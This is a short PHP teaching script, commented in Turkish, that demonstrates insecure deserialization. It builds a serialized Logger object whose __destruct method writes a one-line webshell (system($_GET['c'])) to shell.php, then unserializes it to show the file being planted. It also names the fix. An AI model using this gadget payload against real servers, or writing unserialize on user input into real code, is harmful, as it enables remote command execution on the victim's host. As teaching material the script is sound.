<?php
/**
 * Insecure Deserialization — POP chain demo
 * Çalıştır:  php pop_chain.php
 *
 * Zafiyet: unserialize() saldırgan kontrollü veri alınca, canlanan nesnenin
 * magic method'ları (__wakeup/__destruct) otomatik tetiklenir. Bu method'ların
 * içindeki tehlikeli çağrı (burada file_put_contents) saldırganın gadget'ı olur.
 */

class Logger {
    public $logfile = "app.log";
    public $data    = "normal log";

    // nesne yok edilirken çalışır → saldırgan buraya düşer
    public function __destruct() {
        file_put_contents($this->logfile, $this->data);
        echo "[__destruct] wrote to {$this->logfile}\n";
    }
}

// --- Saldırgan tarafı: gadget'ı kuran serialized string'i üretmek ---
$evil = new Logger();
$evil->logfile = "shell.php";                  // webroot'a yaz
$evil->data    = "<?php system(\$_GET['c']); ?>"; // webshell içeriği
$payload = serialize($evil);
echo "Attacker payload:\n$payload\n\n";

// --- Sunucu tarafı (zafiyetli): kullanıcı girdisini unserialize ediyor ---
echo "Server unserialize():\n";
unserialize($payload);   // __destruct tetiklenir → shell.php oluşur

echo "\nOlusan dosya (shell.php):\n";
echo file_get_contents("shell.php") . "\n";

/*
 * Gerçek senaryo: unserialize($_COOKIE['session']) gibi.
 * Saldırgan kendi serialized nesnesini cookie'ye koyar → magic method RCE.
 * Fix: unserialize yerine json_decode; mecbursa unserialize($x, ['allowed_classes'=>false]).
 * Temizlik: rm shell.php app.log
 */
